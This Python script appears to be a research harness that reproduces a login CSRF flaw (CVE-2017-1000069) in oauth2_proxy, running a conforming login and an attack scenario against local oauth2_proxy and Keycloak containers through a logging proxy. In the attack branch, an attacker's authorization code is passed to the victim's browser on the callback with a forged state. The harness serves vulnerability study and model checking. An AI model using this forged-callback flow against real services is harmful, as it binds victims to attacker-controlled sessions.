"""CVE-2017-1000069 (GHSA-rrm8-32g4-w8m3), oauth2_proxy: callback accepted without a check of the state.
One run per call: starts the MSC Logger (HEAD jar) with a User-Agent listener (11150) and a Client back-channel
listener (11151), drives one browser-like scenario through it against oauth2_proxy (container, port 11152) and the
case's own Keycloak (port 11153, realm msc-rs-csrfpkce), then checks the capture with the shipped model.

Usage: run_op_csrf.py <release 2.1|2.2> <scenario conform|attack> <n> <secrets.env> <cookie-secret file>
Scenarios: conform = a login of the victim (alice); attack = the attacker (mallory) obtains a code from the IdP in
his own browser, stops before the callback, and the victim's browser is sent to the callback with that code and a
state that the Client never issued (state given by --state, default "x").
Writes only claims/tags (events.jsonl) and the checker report under the run directory, never tokens or codes."""
import html, json, os, re, subprocess, sys, time, urllib.parse, urllib.request, http.cookiejar
HERE = os.path.dirname(os.path.abspath(__file__))
S = os.environ['CSRFPKCE_SCRATCH']  # scratch directory (jar copy, release binaries, Java deps); not in the repository
JAR = os.path.join(S, 'jar', 'msc-logger-2-head.jar')
MODEL = os.path.join(HERE, 'models', 'reference-oidc-code-confidential.json')
JAVA = '/Library/Java/JavaVirtualMachines/temurin-17.jdk/Contents/Home/bin/java'
P_UA, P_BACK, P_OP, P_KC = 11150, 11151, 11152, 11153
REALM = '/realms/msc-rs-csrfpkce'
OIDC = REALM + '/protocol/openid-connect'
OP = f'http://localhost:{P_OP}'
KC = f'http://localhost:{P_KC}'
rel, scen, n, secfile, cookfile = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5]
state_val = sys.argv[6] if len(sys.argv) > 6 else 'x'
SEC = dict(l.strip().split('=', 1) for l in open(secfile) if '=' in l)
TAG = {'x': '', '/': '-slash'}.get(state_val, '-other') if scen == 'attack' else ''
RUN = os.path.join(HERE, 'runs', f'{rel}-{scen}{TAG}-{n}')
os.makedirs(RUN, exist_ok=True)
LOG = open(os.path.join(RUN, 'driver.log'), 'w')


def config():
    hosts = [f'localhost:{P_KC}', f'localhost.:{P_KC}']
    ep = []
    for h in hosts:
        ep += [{'actor': 'AS', 'host': h, 'path': OIDC + '/auth', 'methods': ['GET']},
               {'actor': 'AS', 'host': h, 'path': REALM + '/login-actions/authenticate', 'methods': ['POST']},
               {'actor': 'AS', 'host': h, 'path': OIDC + '/token', 'methods': ['POST']}]
    ep += [{'actor': 'Client', 'host': f'localhost:{P_OP}', 'path': '/oauth2/callback', 'methods': ['GET']},
           {'actor': 'Client', 'host': f'localhost:{P_OP}', 'path': '/oauth2/start', 'methods': ['GET']},
           {'actor': 'Client', 'host': f'localhost:{P_OP}', 'path': '/', 'methods': ['GET']}]
    return {'protocol': 'OIDC', 'sessionId': f'{rel}-{scen}-{n}', 'webapp': '', 'eventLog': 'events.jsonl', 'keepAnomalous': True,
            'defaultSource': 'User-Agent', 'listeners': {str(P_UA): 'User-Agent', str(P_BACK): 'Client'}, 'endpoints': ep,
            'labels': [
                {'label': 'AuthRequest', 'generic': 'Request', 'path': OIDC + '/auth', 'mandatoryParams': ['response_type', 'client_id', 'redirect_uri']},
                {'label': 'AuthResponse', 'generic': 'Response', 'path': REALM + '/login-actions/authenticate', 'requiredParams': ['code']},
                {'label': 'TokenRequest', 'generic': 'Request', 'path': OIDC + '/token', 'mandatoryParams': ['grant_type', 'code']},
                {'label': 'TokenResponse', 'generic': 'Response', 'path': OIDC + '/token', 'mandatoryParams': ['access_token']},
                {'label': 'Callback', 'generic': 'Request', 'path': '/oauth2/callback', 'mandatoryParams': ['code']},
                {'label': 'LoginInit', 'generic': 'Request', 'path': '/oauth2/start'},
                {'label': 'AppAccess', 'generic': 'Request', 'path': '/'}],
            'metadata': ['response_type', 'client_id', 'redirect_uri', 'scope', 'state', 'nonce', 'code', 'iss', 'session_state',
                         'grant_type', 'access_token', 'id_token', 'token_type', 'expires_in', 'error', 'error_description',
                         'Authorization', 'Cache-Control', 'Pragma', 'WWW-Authenticate']}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


class Browser:
    def __init__(self, name):
        self.name, self.jar = name, {}
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({'http': f'http://127.0.0.1:{P_UA}'}), NoRedirect)

    def req(self, url, data=None):
        h = {}
        ck = self.jar.get(urllib.parse.urlparse(url).netloc, {})
        if ck:
            h['Cookie'] = '; '.join(f'{k}={v}' for k, v in ck.items())
        body = urllib.parse.urlencode(data).encode() if data is not None else None
        r = urllib.request.Request(url, data=body, headers=h)
        try:
            resp = self.opener.open(r, timeout=30)
            code, headers, text = resp.status, resp.headers, resp.read().decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            code, headers, text = e.code, e.headers, e.read().decode('utf-8', 'replace')
        for sc in headers.get_all('Set-Cookie') or []:
            nv = sc.split(';', 1)[0]
            k, _, v = nv.partition('=')
            self.jar.setdefault(urllib.parse.urlparse(url).netloc, {})[k.strip()] = v.strip()
        LOG.write(f'{self.name} {code} {urllib.parse.urlparse(url).path}' + (' -> ' + urllib.parse.urlparse(headers["Location"]).path if headers.get('Location') else '') + '\n')
        return code, headers, text

    def login(self, start_url, user, pw):
        code, h, _ = self.req(start_url)
        loc = h['Location']
        code, h, text = self.req(loc)
        m = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]+)"', text)
        assert m, 'no login form'
        code, h, _ = self.req(html.unescape(m.group(1)), {'username': user, 'password': pw, 'credentialId': ''})
        assert code == 302, f'login {code}'
        return h['Location']


def logger_start():
    p = subprocess.Popen([JAVA, '-cp', JAR, 'eu.fbk.msclogger.StandaloneProxy', 'config.json'], cwd=RUN,
                         stdout=open(os.path.join(RUN, 'proxy.log'), 'w'), stderr=subprocess.STDOUT)
    for _ in range(120):
        if subprocess.run(['lsof', '-ti', f'tcp:{P_UA}', '-sTCP:LISTEN'], capture_output=True).stdout.strip() and \
           subprocess.run(['lsof', '-ti', f'tcp:{P_BACK}', '-sTCP:LISTEN'], capture_output=True).stdout.strip():
            return p
        time.sleep(0.25)
    raise SystemExit('logger did not listen')


json.dump(config(), open(os.path.join(RUN, 'config.json'), 'w'), indent=1)
proc = logger_start()
outcome = None
try:
    if scen == 'conform':
        b = Browser('victim')
        cb = b.login(OP + '/oauth2/start', SEC['VICTIM'], SEC['VICTIM_PASSWORD'])
        code, h, _ = b.req(cb)
        code, h, _ = b.req(urllib.parse.urljoin(cb, h['Location']))
        code, h, _ = b.req(OP + '/')
        outcome = code
    else:
        mal = Browser('attacker')
        loc = mal.login(OP + '/oauth2/start', SEC['ATTACKER'], SEC['ATTACKER_PASSWORD'])
        code_val = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query)['code'][0]
        victim = Browser('victim')
        cb = f'{OP}/oauth2/callback?' + urllib.parse.urlencode({'code': code_val, 'state': state_val})
        code, h, _ = victim.req(cb)
        LOG.write(f'callback status {code}\n')
        code, h, _ = victim.req(urllib.parse.urljoin(cb, h['Location']) if code == 302 else OP + '/')
        code, h, _ = victim.req(OP + '/')
        outcome = code
    LOG.write(f'outcome {outcome}\n')
finally:
    time.sleep(1)
    proc.terminate(); proc.wait(timeout=20)
    LOG.close()
